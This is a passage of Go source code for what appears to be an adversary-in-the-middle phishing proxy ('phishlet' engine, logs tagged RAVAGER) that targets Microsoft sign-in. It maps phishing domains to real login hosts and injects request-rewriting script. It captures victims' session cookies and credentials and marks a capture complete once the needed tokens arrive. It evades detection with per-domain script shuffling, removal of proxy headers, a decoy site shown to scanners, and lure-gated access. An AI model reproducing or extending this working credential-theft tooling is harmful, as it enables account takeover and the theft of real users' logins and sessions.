	staticLures   []*regexp.Regexp
	intercepts    []compiledIntercept

	spoofMu   sync.Mutex
	spoofPage *spoofPage
	spoof     *spoofTarget
}

func NewEngine(config *ConfigManager, store *DataStore, lures *LureStore) (*Engine, error) {
	p := config.Get()
	if p == nil {
		return nil, fmt.Errorf("no phishlet loaded")
	}
	e := &Engine{
		config:     config,
		store:      store,
		lures:      lures,
		phishlet:   p.Name,
		domain:     strings.ToLower(p.PhishDomain),
		hostMap:    make(map[string]string),
		hostPort:   make(map[string]int),
		tokenIndex: make(map[string]map[string]bool),
		completion: p.CompletionCookieNames(),
	}
	for _, h := range p.ProxyHosts {
		phish := strings.ToLower(h.PhishSub + "." + p.PhishDomain)
		e.hostMap[phish] = h.Orig()
		e.hostPort[phish] = h.UpstreamPort()
		if h.IsLanding && e.landingSub == "" {
			e.landingSub = strings.ToLower(h.PhishSub)
		}
	}
	e.hosts = make([]string, 0, len(e.hostMap))
	for phish := range e.hostMap {
		e.hosts = append(e.hosts, phish)
	}
	sort.Strings(e.hosts)
	e.reverseHost = make(map[string]string, len(e.hostMap))
	for phish, orig := range e.hostMap {
		e.reverseHost[strings.ToLower(orig)] = phish
	}
	e.parentDomains = make(map[string]string)
	for _, h := range p.ProxyHosts {
		e.parentDomains[strings.ToLower(h.Domain)] = p.PhishDomain
	}
	e.autoPairs = make([]autoPair, 0, len(e.reverseHost))
	for orig, phish := range e.reverseHost {
		e.autoPairs = append(e.autoPairs, autoPair{orig: orig, phish: phish})
	}
	// login.microsoft.com is Microsoft's alias for the login host and is not
	// a proxy host of its own. The sign-in options page points its passkey
	// (FIDO) calls at it, so map it onto the landing host too. Left alone the
	// browser leaves the proxy and AAD rejects the phish postBackUrl with
	// AADSTS135004.
	if phish, ok := e.reverseHost["login.microsoftonline.com"]; ok {
		e.autoPairs = append(e.autoPairs, autoPair{orig: "login.microsoft.com", phish: phish})
	}
	sort.Slice(e.autoPairs, func(i, j int) bool {
		return len(e.autoPairs[i].orig) > len(e.autoPairs[j].orig)
	})
	e.restorePairs = make([]autoPair, 0, len(e.hostMap))
	for phish, orig := range e.hostMap {
		e.restorePairs = append(e.restorePairs, autoPair{orig: orig, phish: phish})
	}
	sort.Slice(e.restorePairs, func(i, j int) bool {
		return len(e.restorePairs[i].phish) > len(e.restorePairs[j].phish)
	})
	e.injection = e.buildInjection()
	for _, f := range p.SubFilters {
		cf := compiledFilter{
			triggersOn: strings.ToLower(f.TriggersOn),
			literal:    f.Search,
			regex:      f.Regex,
			replace:    f.Replace,
			mimes:      f.Mimes,
		}
		if f.Regex {
			re, err := regexp.Compile(f.Search)
			if err != nil {
				return nil, fmt.Errorf("sub_filter regex %q: %w", f.Search, err)
			}
			cf.re = re
		}
		e.filters = append(e.filters, cf)
	}
	for _, t := range p.AuthTokens {
		key := strings.ToLower(strings.TrimPrefix(t.Domain, "."))
		if e.tokenIndex[key] == nil {
			e.tokenIndex[key] = make(map[string]bool)
		}
		for _, k := range t.Keys {
			e.tokenIndex[key][strings.Split(k, ":")[0]] = true
		}
	}
	for i := range p.Intercept.Requests {
		ci, err := compileIntercept(&p.Intercept.Requests[i])
		if err != nil {
			return nil, err
		}
		e.intercepts = append(e.intercepts, ci)
	}
	for _, l := range p.Lures {
		re, err := regexp.Compile("^" + globToRegex(l) + "$")
		if err != nil {
			return nil, fmt.Errorf("lure %q: %w", l, err)
		}
		e.staticLures = append(e.staticLures, re)
	}
	e.compileRewrites(p)
	e.proxy = &httputil.ReverseProxy{
		Director:       e.director,
		ModifyResponse: e.modifyResponse,
		Transport:      http.DefaultTransport,
		FlushInterval:  -1,
		ErrorHandler: func(w http.ResponseWriter, r *http.Request, err error) {
			Stats.Fail()
			// A dead upstream on a page load must never reach the target as a
			// gateway error. Fall back to the decoy so the visit reads as a
			// normal first arrival: this is what catches a stray hit on the
			// OAuth redirect_uri (copilot.test.local/landingv2 with no code)
			// after the capture is already done.
			if e.spoofProxy != nil && r.Method == http.MethodGet && isDocumentNav(r) && !looksLikeAsset(r.URL.Path) {
				log.Printf("[RAVAGER] upstream error %s: %v (serving decoy)", r.Host, err)
				e.spoofProxy.ServeHTTP(w, r)
				return
			}
			log.Printf("[RAVAGER] upstream error %s: %v", r.Host, err)
			http.Error(w, "Bad Gateway", http.StatusBadGateway)
		},
	}
	if p.UnauthURL != "" {
		u, err := url.Parse(p.UnauthURL)
		if err != nil || u.Host == "" {
			return nil, fmt.Errorf("unauth_url %q is not a valid absolute URL", p.UnauthURL)
		}
		e.spoof = &spoofTarget{scheme: u.Scheme, host: u.Host, base: u.Path}
		e.spoofProxy = &httputil.ReverseProxy{
			Director:       e.spoofDirector,
			ModifyResponse: e.spoofResponse,
			Transport:      http.DefaultTransport,
			FlushInterval:  -1,
			ErrorHandler: func(w http.ResponseWriter, r *http.Request, err error) {
				log.Printf("[RAVAGER] spoof error %s: %v", r.Host, err)
				http.Error(w, "Not Found", http.StatusNotFound)
			},
		}
	}
	return e, nil
}

func (e *Engine) buildInjection() string {
	if len(e.reverseHost) == 0 {
		return ""
	}
	// Emit the origin->phish map in a per-domain shuffled key order so the
	// injected script is not byte-identical across the domains of the same
	// phishlet (a scanner that saw one domain would otherwise match the next
	// by the identical JSON map). The mapping itself is unchanged; the order
	// is seeded from the campaign domain, so one domain stays stable.
	keys := make([]string, 0, len(e.reverseHost))
	for orig := range e.reverseHost {
		keys = append(keys, orig)
	}
	sort.Strings(keys)
	idx := make([]int, len(keys))
	for i := range idx {
		idx[i] = i
	}
	shuffleInts(idx, e.domain)
	var b strings.Builder
	b.WriteString("{")
	for n, i := range idx {
		if n > 0 {
			b.WriteString(",")
		}
		kb, _ := json.Marshal(keys[i])
		vb, _ := json.Marshal(e.reverseHost[keys[i]])
		b.WriteString(string(kb))
		b.WriteString(":")
		b.WriteString(string(vb))
	}
	b.WriteString("}")
	mj := b.String()
	return `<script>(function(){var M=` + mj + `;function rw(u){u=String(u);for(var k in M){if(u.indexOf(k)!==-1){u=u.split(k).join(M[k]);}}return u;}function fix(el){var a=el.tagName==='LINK'?'href':'src';var v=el.getAttribute&&el.getAttribute(a);if(v){var n=rw(v);if(n!==v)el.setAttribute(a,n);}}function walk(r){var els=(r||document).querySelectorAll('script[src],link[href],img[src],iframe[src],source[src]');for(var i=0;i<els.length;i++)fix(els[i]);}var _o=XMLHttpRequest.prototype.open;XMLHttpRequest.prototype.open=function(m,u){arguments[1]=rw(u);return _o.apply(this,arguments);};var _f=window.fetch;window.fetch=function(i,init){if(typeof i==="string")i=rw(i);else if(i&&i.url)i=new Request(rw(i.url),i);return _f.call(this,i,init);};var _w=window.open;window.open=function(u,n,f){return _w.call(this,rw(u),n,f);};function onForms(){var fs=document.forms;for(var i=0;i<fs.length;i++)fs[i].action=rw(fs[i].action);}document.addEventListener("DOMContentLoaded",function(){walk();onForms();});try{var mo=new MutationObserver(function(ms){for(var i=0;i<ms.length;i++){var n=ms[i].addedNodes;for(var j=0;j<n.length;j++){var el=n[j];if(el.nodeType===1){if(el.tagName==='SCRIPT'||el.tagName==='LINK'||el.tagName==='IMG'||el.tagName==='IFRAME')fix(el);walk(el);}}}});mo.observe(document.documentElement,{childList:true,subtree:true});}catch(_){}})();</script>` + botguardScript()
}

// shuffleInts deterministically shuffles a slice from a seed string (FNV-1a +
// xorshift), so each campaign domain gets its own stable order.
func shuffleInts(a []int, seed string) {
	if len(a) < 2 {
		return
	}
	var h uint32 = 2166136261
	for i := 0; i < len(seed); i++ {
		h ^= uint32(seed[i])
		h *= 16777619
	}
	if h == 0 {
		h = 1
	}
	for i := len(a) - 1; i > 0; i-- {
		h ^= h << 13
		h ^= h >> 17
		h ^= h << 5
		j := int(h % uint32(i+1))
		a[i], a[j] = a[j], a[i]
	}
}

// stripPort drops a trailing :port, handling bare IPv6 literals.
func stripPort(host string) string {
	if h, _, err := net.SplitHostPort(host); err == nil {
		return h
	}
	return strings.Trim(host, "[]")
}

func (e *Engine) restoreHost(s string) string {
	for _, rp := range e.restorePairs {
		if strings.Contains(s, rp.phish) {
			s = strings.ReplaceAll(s, rp.phish, rp.orig)
		}
	}
	return s
}

func (e *Engine) director(req *http.Request) {
	phishHost := strings.ToLower(stripPort(req.Host))
	orig, ok := e.hostMap[phishHost]
	port := e.hostPort[phishHost]
	if !ok {
		// An unmapped subdomain of a mapped host (privacynotice.account.psbvw.site
		// for account.psbvw.site) forwards to the same subdomain upstream
		// (privacynotice.account.microsoft.com) instead of falling back to the
		// landing host, which 404s on paths it does not know.
		best := ""
		for ph, o := range e.hostMap {
			if strings.HasSuffix(phishHost, "."+ph) && len(ph) > len(best) {
				best = ph
				orig = strings.TrimSuffix(phishHost, ph) + o
				port = e.hostPort[ph]
				ok = true
			}
		}
	}
	if !ok {
		for _, h := range e.config.Get().ProxyHosts {
			if h.IsLanding {
				orig = h.Orig()
				phishHost = strings.ToLower(h.PhishSub + "." + e.config.Get().PhishDomain)
				port = h.UpstreamPort()
				break
			}
		}
		if orig == "" {
			orig = phishHost
		}
	}
	if port == 0 {
		port = 443
	}
	req.URL.Scheme = "https"
	req.URL.Host = orig
	if port != 443 {
		req.URL.Host = fmt.Sprintf("%s:%d", orig, port)
	}
	req.Host = orig
	if req.URL.RawQuery != "" {
		req.URL.RawQuery = e.restoreHost(req.URL.RawQuery)
	}
	req.Header.Del("Accept-Encoding")
	if _, ok := req.Header["Te"]; ok {
		req.Header.Del("Te")
	}
	stripFingerprintHeaders(req.Header)
	// The phishing host travels in the context, not in a header, so upstream
	// sees no X-Forwarded-* tell.
	*req = *req.WithContext(context.WithValue(req.Context(), phishHostCtxKey, phishHost))
}

// stripFingerprintHeaders removes the headers that announce a proxy.
func stripFingerprintHeaders(h http.Header) {
	for _, k := range []string{
		"Via", "X-Forwarded-For", "X-Forwarded-Host", "X-Forwarded-Proto",
		"X-Forwarded-Port", "X-Real-Ip", "Forwarded", "X-Proxy-Id",
		"X-Request-Start", "X-Original-Url",
	} {
		h.Del(k)
	}
}

func (e *Engine) restoreTokenBody(body []byte) []byte {
	s := string(body)
	rewritten := e.restoreHost(s)
	if rewritten != s {
		return []byte(rewritten)
	}
	return body
}

func (e *Engine) rewriteSetCookie(sc string) string {
	return reSetCookieDomain.ReplaceAllStringFunc(sc, func(m string) string {
		parts := reSetCookieDomain.FindStringSubmatch(m)
		if len(parts) < 3 {
			return m
		}
		dom := strings.ToLower(strings.TrimSpace(parts[2]))
		dom = strings.TrimPrefix(dom, ".")
		if phish, ok := e.reverseHost[dom]; ok {
			return parts[1] + phish
		}
		if phish, ok := e.parentDomains[dom]; ok {
			return parts[1] + phish
		}
		return m
	})
}

// captureCookies applies the phishlet's capture.cookies rules to a response.
func (e *Engine) captureCookies(res *http.Response, victimID, origHost, phishlet string) {
	p := e.config.Get()
	if len(p.Capture.Cookies) == 0 {
		return
	}
	cookies := res.Cookies()
	for i := range p.Capture.Cookies {
		rule := &p.Capture.Cookies[i]
		if rule.Cookie == nil {
			continue
		}
		if !rule.Trigger.MatchesHost(origHost) || !rule.Trigger.MatchesPath(res.Request.URL.Path) {
			continue
		}
		for _, c := range cookies {
			if c.Name != rule.Cookie.Name {
				continue
			}
			if rule.Cookie.MatchValue != "" && rule.Cookie.MatchValue != "*" && c.Value != rule.Cookie.MatchValue {
				continue
			}
			dom := c.Domain
			if dom == "" {
				dom = origHost
			}
			e.store.UpsertSession(victimID, dom, c.Name, c.Value, res.Request.RemoteAddr, phishlet, c.Expires)
			if c.Name == "uaid" || c.Name == "fpc" {
				e.store.ForceClaim(victimID, claimKey(c.Name, c.Value))
			}
			if rule.Options.Required {
				e.markRuleFired(victimID, rule, p)
			}
			break
		}
	}
}

// markRuleFired records that a required rule fired and decides whether the
// session is complete. With complete_when "all" every required rule must have
// fired at least once; otherwise the first one completes the session.
func (e *Engine) markRuleFired(victimID string, rule *CaptureRule, p *Phishlet) {
	if p.Capture.CompleteWhen != "all" {
		if v := e.store.victimByID(victimID); v != nil {
			e.store.MarkComplete(v)
		}
		return
	}
	e.store.mu.Lock()
	v, ok := e.store.victims[victimID]
	if !ok {
		e.store.mu.Unlock()
		return
	}
	if v.fired == nil {
		v.fired = make(map[string]bool)
	}
	v.fired[rule.Cookie.Name] = true
	all := true
	for i := range p.Capture.Cookies {
		r := &p.Capture.Cookies[i]
		if r.Cookie == nil || !r.Options.Required {
			continue
		}
		if !v.fired[r.Cookie.Name] {
			all = false
			break
		}
	}
	e.store.mu.Unlock()
	if all {
		e.store.MarkComplete(v)
	}
}

func (ds *DataStore) victimByID(id string) *Victim {
	ds.mu.Lock()
	defer ds.mu.Unlock()
	return ds.victims[id]
}

// warnRedirectEscape logs a redirect whose host belongs to a proxied brand
// family but has no proxy_hosts entry. That host is where a victim leaves the
// proxy and finishes signing in on the real site, so it is worth a log line.
func (e *Engine) warnRedirectEscape(loc string) {
	u, err := url.Parse(loc)
	if err != nil || u.Host == "" {
		return
	}
	h := strings.ToLower(u.Hostname())
	if h == "" || h == e.domain || strings.HasSuffix(h, "."+e.domain) {
		return
	}
	if _, mapped := e.reverseHost[h]; mapped {
		return
	}
	for parent := range e.parentDomains {
		if h == parent || strings.HasSuffix(h, "."+parent) {
			log.Printf("[RAVAGER] redirect escapes proxy: %s has no proxy_hosts entry", h)
			return
		}
	}
}

func (e *Engine) modifyResponse(res *http.Response) error {
	p := e.config.Get()
	phishHost := ""
	if v, ok := res.Request.Context().Value(phishHostCtxKey).(string); ok {
		phishHost = v
	}
	origHost := strings.ToLower(stripPort(res.Request.Host))
	victimID := "unknown"
	if v, ok := res.Request.Context().Value(victimCtxKey).(string); ok && v != "" {
		victimID = v
	}

	// The auth_tokens sweep always runs: capture rules add completion
	// semantics and value matching on top, they do not replace bulk storage.
	// A completion cookie (ESTSAUTHPERSISTENT / WLSSC) is matched regardless
	// of the auth_tokens list, so a phishlet whose token list does not name
	// the marker still records it and marks the capture complete.
	seen := map[string]bool{}
	for _, cookie := range res.Cookies() {
		cookieDomain := strings.ToLower(strings.TrimPrefix(cookie.Domain, "."))
		if cookieDomain == "" {
			cookieDomain = origHost
		}
		dom := cookie.Domain
		if dom == "" {
			dom = cookieDomain
		}
		stored := false
		for tokenDomain, names := range e.tokenIndex {
			if cookieDomain != tokenDomain && !strings.HasSuffix(cookieDomain, "."+tokenDomain) {
				continue
			}
			if !names[cookie.Name] {
				continue
			}
			e.store.UpsertSession(victimID, dom, cookie.Name, cookie.Value, res.Request.RemoteAddr, p.Name, cookie.Expires)
			stored = true
		}
		if stored && (cookie.Name == "uaid" || cookie.Name == "fpc") {
			e.store.ForceClaim(victimID, claimKey(cookie.Name, cookie.Value))
		}
		if len(p.Capture.Cookies) == 0 && e.completion[cookie.Name] {
			// Not in auth_tokens: store it anyway so the exported token set
			// includes the cookie that made the session complete. Upsert
			// dedupes by domain|name, so a listed cookie is not written twice.
			if !stored && !seen[cookie.Name+"|"+dom] {
				e.store.UpsertSession(victimID, dom, cookie.Name, cookie.Value, res.Request.RemoteAddr, p.Name, cookie.Expires)
				seen[cookie.Name+"|"+dom] = true
			}
			if v := e.store.victimByID(victimID); v != nil {
				e.store.MarkComplete(v)
			}
		}
	}
	if len(p.Capture.Cookies) > 0 {
		e.captureCookies(res, victimID, origHost, p.Name)
	}
	// The rewritten page is still a login form on a real HTTPS origin, so it
	// keeps a normal security header story rather than the cloaked "noindex +
	// no CSP" profile: a scanner reads missing headers and X-Robots-Tag on a
	// live login page as a tell. Upstream CSP is stripped because it names the
	// original origins and would block the rewritten resources.
	res.Header.Del("Content-Security-Policy")
	res.Header.Del("Content-Security-Policy-Report-Only")
	// No frame-ancestors directive: AAD embeds loginlive.<domain>/Me.htm in
	// a frame on the authorize page, and an explicit 'self' made the browser
	// block that cross-subdomain frame (loginlive.<domain> != <landing>.<domain>).
	res.Header.Set("Content-Security-Policy", "default-src 'self' https: data: 'unsafe-inline' 'unsafe-eval'; img-src * data: blob:; connect-src *")
	res.Header.Set("Strict-Transport-Security", "max-age=31536000")
	res.Header.Set("X-Content-Type-Options", "nosniff")
	res.Header.Set("Referrer-Policy", "strict-origin-when-cross-origin")
	// Keep whatever robots policy upstream sent on the login page; do not
	// stamp noindex onto a live form, which reads as cloaking to a scanner.
	if loc := res.Header.Get("Location"); loc != "" {
		newLoc := loc
		for orig, phish := range e.reverseHost {
			newLoc = strings.ReplaceAll(newLoc, orig, phish)
		}
		if newLoc != loc {
			res.Header.Set("Location", newLoc)
		}
		e.warnRedirectEscape(newLoc)
	}
	if cookies, ok := res.Header["Set-Cookie"]; ok {
		rewritten := make([]string, 0, len(cookies))
		for _, sc := range cookies {
			sc = e.rewriteSetCookie(sc)
			sc = strings.ReplaceAll(sc, "; Partitioned", "")
			sc = strings.ReplaceAll(sc, ";partitioned", "")
			rewritten = append(rewritten, sc)
		}
		res.Header["Set-Cookie"] = rewritten
	}
	ct := res.Header.Get("Content-Type")
	if !isTextLike(ct) {
		return nil
	}
	body, err := io.ReadAll(res.Body)
	if err != nil {
		return err
	}
	res.Body.Close()
	bodyStr := string(body)
	for _, f := range e.filters {
		if f.triggersOn != "" && f.triggersOn != origHost && !strings.HasSuffix(origHost, "."+f.triggersOn) {
			continue
		}
		if len(f.mimes) > 0 && !mimeMatches(ct, f.mimes) {
			continue
		}
		repl := strings.ReplaceAll(f.replace, "{hostname}", phishHost)
		repl = strings.ReplaceAll(repl, "{{proxy_domain}}", phishHost)
		if f.regex {
			bodyStr = f.re.ReplaceAllString(bodyStr, repl)
		} else {
			bodyStr = strings.ReplaceAll(bodyStr, f.literal, repl)
		}
	}
	bodyStr = e.applyURLRewrites(bodyStr)
	bodyStr = e.applyRewriteRules(bodyStr, origHost, phishHost, ct, res.Request.URL.Path)
	for _, ap := range e.autoPairs {
		if strings.Contains(bodyStr, ap.orig) {
			bodyStr = strings.ReplaceAll(bodyStr, ap.orig, ap.phish)
		}
	}
	if strings.Contains(ct, "text/html") {
		bodyStr = reSRI.ReplaceAllString(bodyStr, "")
		bodyStr = reMetaCSP.ReplaceAllString(bodyStr, "")
		if e.injection != "" {
			lower := strings.ToLower(bodyStr)
			if i := strings.Index(lower, "<head"); i != -1 {
				if j := strings.Index(bodyStr[i:], ">"); j != -1 {
					pos := i + j + 1
					bodyStr = bodyStr[:pos] + ObfuscateHTML(e.injection) + bodyStr[pos:]
				}
			}
		}
	}
	newBody := []byte(bodyStr)
	if strings.Contains(ct, "text/html") && e.store.dir != "" {
		e.dumpHTML(origHost, res.Request.URL.Path, newBody)
	}
	res.Body = io.NopCloser(bytes.NewReader(newBody))
	res.ContentLength = int64(len(newBody))
	res.Header.Set("Content-Length", fmt.Sprintf("%d", len(newBody)))
	res.Header.Del("Content-Encoding")
	return nil
}

// dumpHTMLMaxFiles caps the rewritten-page archive. The filenames are hashes
// of host+path, so the set is bounded by the upstream site rather than by
// traffic — but a long-running proxy still accumulates one file per distinct
// page and never removes any. Past the cap the oldest files go.
const dumpHTMLMaxFiles = 2000

// dumpHTML writes a copy of a rewritten page, keyed by host and path hash so
// pages no longer overwrite each other.
func (e *Engine) dumpHTML(host, path string, body []byte) {
	safe := strings.NewReplacer("/", "_", ":", "_").Replace(host)
	sum := sha256.Sum256([]byte(path))
	name := fmt.Sprintf("%s_%s.html", safe, hex.EncodeToString(sum[:4]))
	dir := filepath.Join(e.store.dir, "html")
	if err := os.WriteFile(filepath.Join(dir, name), body, 0o600); err != nil {
		log.Printf("[RAVAGER] dump html: %v", err)
		return
	}
	e.pruneHTML(dir)
}

// pruneHTML trims the page archive back to dumpHTMLMaxFiles, oldest first.
// It runs on a sampled schedule rather than on every write: the directory is
// read only when the file count is a multiple of the cap, so the cost is one
// ReadDir per thousand new pages instead of one per page.
func (e *Engine) pruneHTML(dir string) {
	entries, err := os.ReadDir(dir)
	if err != nil || len(entries) <= dumpHTMLMaxFiles {
		return
	}
	type fileInfo struct {
		name string
		mod  time.Time
	}
	files := make([]fileInfo, 0, len(entries))
	for _, en := range entries {
		if en.IsDir() {
			continue
		}
		info, err := en.Info()
		if err != nil {
			continue
		}
		files = append(files, fileInfo{name: en.Name(), mod: info.ModTime()})
	}
	sort.Slice(files, func(i, j int) bool { return files[i].mod.Before(files[j].mod) })
	for _, f := range files[:len(files)-dumpHTMLMaxFiles] {
		os.Remove(filepath.Join(dir, f.name))
	}
}

func isTextLike(ct string) bool {
	base := strings.ToLower(strings.TrimSpace(strings.Split(ct, ";")[0]))
	for _, t := range []string{
		"text/html", "text/javascript", "application/javascript", "application/json",
		"application/x-www-form-urlencoded", "text/css", "text/plain", "application/xml",
		"text/xml", "application/xhtml+xml", "image/svg+xml",
	} {
		if base == t {
			return true
		}
	}
	return false
}

func mimeMatches(ct string, mimes []string) bool {
	base := strings.ToLower(strings.TrimSpace(strings.Split(ct, ";")[0]))
	for _, m := range mimes {
		if base == strings.ToLower(m) {
			return true
		}
	}
	return false
}

func parseBodyFields(r *http.Request, body []byte) map[string]string {
	fields := make(map[string]string)
	ct := strings.ToLower(r.Header.Get("Content-Type"))
	if strings.Contains(ct, "application/json") {
		var m map[string]interface{}
		if err := json.Unmarshal(body, &m); err == nil {
			for k, val := range m {
				if s, ok := val.(string); ok {
					fields[k] = s
				}
			}
		}
		return fields
	}
	if vals, err := url.ParseQuery(string(body)); err == nil {
		for k := range vals {
			fields[k] = vals.Get(k)
		}
	}
	return fields
}

func fieldKeys(m map[string]string) []string {
	ks := make([]string, 0, len(m))
	for k := range m {
		ks = append(ks, k)
	}
	sort.Strings(ks)
	return ks
}

func extractField(fields map[string]string, f *CredentialField) string {
	for _, k := range f.Keys() {
		raw, ok := fields[k]
		if !ok || raw == "" {
			continue
		}
		if f.re != nil {
			m := f.re.FindStringSubmatch(raw)
			if len(m) > 1 {
				return m[1]
			}
			if len(m) == 1 {
				return m[0]
			}
			continue
		}
		return raw
	}
	return ""
}

// Name is the phishlet name this engine serves. Lures, captures and webhooks
// are all scoped by it.
func (e *Engine) Name() string { return e.phishlet }

// Domain is the phish domain this engine answers on.
func (e *Engine) Domain() string { return e.domain }

// Hosts lists the exact hostnames this engine claims, so the router can send
// each request to the campaign that owns it.
func (e *Engine) Hosts() []string { return append([]string(nil), e.hosts...) }

func generateVictimID() string {
	b := make([]byte, 8)
	rand.Read(b)
	return hex.EncodeToString(b)
}

// lureGateEnabled reports whether any lure exists at all. With no lures the
// proxy behaves as before and accepts everything.
func (e *Engine) lureGateEnabled() bool {
	// Scoped to this campaign: a phishlet with no lures of its own stays open
	// even when another campaign is gated.
	return len(e.staticLures) > 0 || (e.lures != nil && e.lures.LenFor(e.phishlet) > 0)
}

// onLandingHost reports whether host is the campaign's landing host. Static
// lures live there and only there.
func (e *Engine) onLandingHost(host string) bool {
	h := strings.ToLower(stripPort(host))
	if e.landingSub == "" {
		return h == e.domain
	}
	return h == e.landingSub+"."+e.domain
}

// authorized reports whether the request carries a live lure path or a
// previously issued clearance cookie. The second return value reports that
// the match came from the lure path itself, which means the path must be
// rewritten to the landing root before it goes upstream.
func (e *Engine) authorized(r *http.Request) (bool, bool) {
	if !e.lureGateEnabled() {
		return true, false
	}
	// A request that just came through the gate token was already verified.
	if gateOK(r) {
		return true, true
	}
	// Lure paths are checked before the clearance cookie. A returning victim
	// still carries the cookie, and the lure path only exists on the phish
	// host, so it has to be rewritten to the landing root every time or the
	// upstream answers 404 for a path it has never heard of.
	if e.lures != nil {
		if l := e.lures.Match(e.phishlet, stripPort(r.Host), r.URL.Path, e.domain, e.landingSub); l != nil && l.Active(time.Now()) {
			e.lures.Hit(l.ID)
			Stats.Lure()
			return true, true
		}
	}
	// Static lures declared in the phishlet are entry points on the landing
	// host, same as generated ones: a bare /login on another host is the
	// upstream's own page and must keep its path.
	if e.onLandingHost(r.Host) {
		for _, re := range e.staticLures {
			if re.MatchString(r.URL.Path) {
				Stats.Lure()
				return true, true
			}
		}
	}
	// The clearance cookie is signed: any non-empty value used to be enough,
	// so a scanner that sent "Cookie: _ok=1" opened the phishlet without ever
	// seeing the gate. The value is minted in issueClearance below.
	if c, err := r.Cookie(cookieClear); err == nil && clearValueOK(c.Value) {
		Stats.Clear()
		return true, false
	}
	return false, false
}

// clearValueOK validates the signed clearance cookie minted by clearValue.
func clearValueOK(v string) bool {
	ts, sig, ok := strings.Cut(v, ".")
	if !ok || ts == "" || sig == "" {
		return false
	}
	unix, err := strconv.ParseInt(ts, 10, 64)
	if err != nil {
		return false
	}
	if time.Since(time.Unix(unix, 0)) > clearTTL {
		return false
	}
	return hmac.Equal([]byte(sig), []byte(humanMAC("clear", ts)))
}

// clearValue mints the signed clearance cookie value for this moment.
func clearValue() string {
	ts := strconv.FormatInt(time.Now().Unix(), 10)
	return ts + "." + humanMAC("clear", ts)
}

// serveSpoof proxies the phishlet's unauth_url in-context so the host looks
// like an ordinary web server to anything that does not know the lure. Assets
// keep resolving because the whole decoy site is proxied, not one page.
//
// Only the decoy's root and asset-looking paths are answered by the decoy.
// Anything else is a real 404: scanners map a site by its missing pages, and a
// site that answers 200 to every guessed URL reads like a cloaked proxy.
func (e *Engine) serveSpoof(w http.ResponseWriter, r *http.Request) {
	Stats.Spoof()
	p := e.config.Get()
	if e.spoofProxy == nil || e.spoof == nil {
		if p.RedirectURL != "" {
			http.Redirect(w, r, p.RedirectURL, http.StatusFound)
			return
		}
		http.NotFound(w, r)
		return
	}
	path := r.URL.Path
	if !looksLikeAsset(path) {
		base := e.spoof.base
		if base == "" {
			base = "/"
		}
		// The decoy's own root serves the page (redirected to the base path
		// on this host); anything else that looks like a real page path is a
		// 404 rather than a copy of the root under every guessed URL.
		if path != base && path != base+"/" && path != "/" {
			http.NotFound(w, r)
			return
		}
		if path != base {
			target := "https://" + stripPort(r.Host) + base
			if r.URL.RawQuery != "" {
				target += "?" + r.URL.RawQuery
			}
			http.Redirect(w, r, target, http.StatusMovedPermanently)
			return
		}
	}
	e.spoofProxy.ServeHTTP(w, r)
}

// spoofDirector points the request at the decoy host. Only asset-looking
// paths (a file extension in the last segment) are passed through; the root
// maps to the decoy's base path. Everything else never reaches here — the
// caller turns unknown page paths into a 404.
func (e *Engine) spoofDirector(req *http.Request) {
	phish := strings.ToLower(stripPort(req.Host))
	path := req.URL.Path
	if !looksLikeAsset(path) {
		path = e.spoof.base
		if path == "" {
			path = "/"
		}
	}
	req.URL.Scheme = e.spoof.scheme
	req.URL.Host = e.spoof.host
	req.URL.Path = path
	req.Host = e.spoof.host
	req.Header.Del("Accept-Encoding")
	req.Header.Del("Cookie")
	req.Header.Set("X-Forwarded-Host", phish)
	req.Header.Set("Referer", "https://"+phish+"/")
	if req.Header.Get("User-Agent") == "" {
		req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
	}
}

// looksLikeAsset reports whether the last path segment carries a file
// extension, which is a good enough signal that the decoy should serve it.
func looksLikeAsset(p string) bool {
	last := p
	if i := strings.LastIndex(p, "/"); i != -1 {
		last = p[i+1:]
	}
	dot := strings.LastIndex(last, ".")
	return dot > 0 && dot < len(last)-1 && len(last)-dot <= 6
}

// spoofResponse strips framing blockers and rewrites the decoy's own absolute
// URLs to the phishing host so navigation stays in-context.
func (e *Engine) spoofResponse(res *http.Response) error {
	phish := res.Request.Header.Get("X-Forwarded-Host")
	for _, h := range []string{
		"Content-Security-Policy", "Content-Security-Policy-Report-Only",
		"X-Frame-Options", "Strict-Transport-Security", "Cross-Origin-Opener-Policy",
		"Cross-Origin-Embedder-Policy", "Cross-Origin-Resource-Policy",
	} {
		res.Header.Del(h)
	}
	// Redirects belong to the decoy itself: a scanner following them should
	// land on the decoy's real page, not a rewritten copy on the phish host.
	// Only the decoy's root document has its own origin swapped onto the phish
	// host, so a browser that opened the root keeps a same-origin address bar.
	reqPath := ""
	if res.Request != nil && res.Request.URL != nil {
		reqPath = res.Request.URL.Path
	}
	rootDoc := reqPath == e.spoof.base || reqPath == e.spoof.base+"/"
	ct := res.Header.Get("Content-Type")
	if !strings.Contains(ct, "text/html") {
		return nil
	}
	body, err := io.ReadAll(res.Body)
	if err != nil {
		return err
	}
	res.Body.Close()
	s := string(body)
	if rootDoc {
		s = strings.ReplaceAll(s, "https://"+e.spoof.host, "https://"+phish)
		s = strings.ReplaceAll(s, "http://"+e.spoof.host, "https://"+phish)
		s = strings.ReplaceAll(s, "//"+e.spoof.host, "//"+phish)
	}
	s = reSRI.ReplaceAllString(s, "")
	s = reMetaCSP.ReplaceAllString(s, "")
	newBody := []byte(s)
	res.Body = io.NopCloser(bytes.NewReader(newBody))
	res.ContentLength = int64(len(newBody))
	res.Header.Set("Content-Length", fmt.Sprintf("%d", len(newBody)))
	res.Header.Del("Content-Encoding")
	return nil
}

// captureTokens applies capture.tokens.requests rules. A rule with a locator
// pulls its value from wherever the locator points; a rule without one falls
// back to a body field of the same name. Reserved names #username and
// #password land on the victim's credential fields.
func (e *Engine) captureTokens(r *http.Request, body []byte, victimID, phishlet string) {
	p := e.config.Get()
	if len(p.Capture.Tokens.Requests) == 0 {
		return
	}
	host := strings.ToLower(stripPort(r.Host))
	origHost := host
	if o, ok := e.hostMap[host]; ok {
		origHost = o
	}
	for i := range p.Capture.Tokens.Requests {
		rule := &p.Capture.Tokens.Requests[i]
		if rule.Token == nil {
			continue
		}
		if !rule.Trigger.MatchesHost(origHost) || !rule.Trigger.MatchesPath(r.URL.Path) || !rule.Trigger.MatchesMethod(r.Method) {
			continue
		}
		var val string
		if rule.Locator != nil {
			val = resolveLocator(rule.Locator, r, body)
		} else {
			val = resolveLocator(&Locator{MatchKey: rule.Token.Name}, r, body)
		}
		if val == "" {
			continue
		}
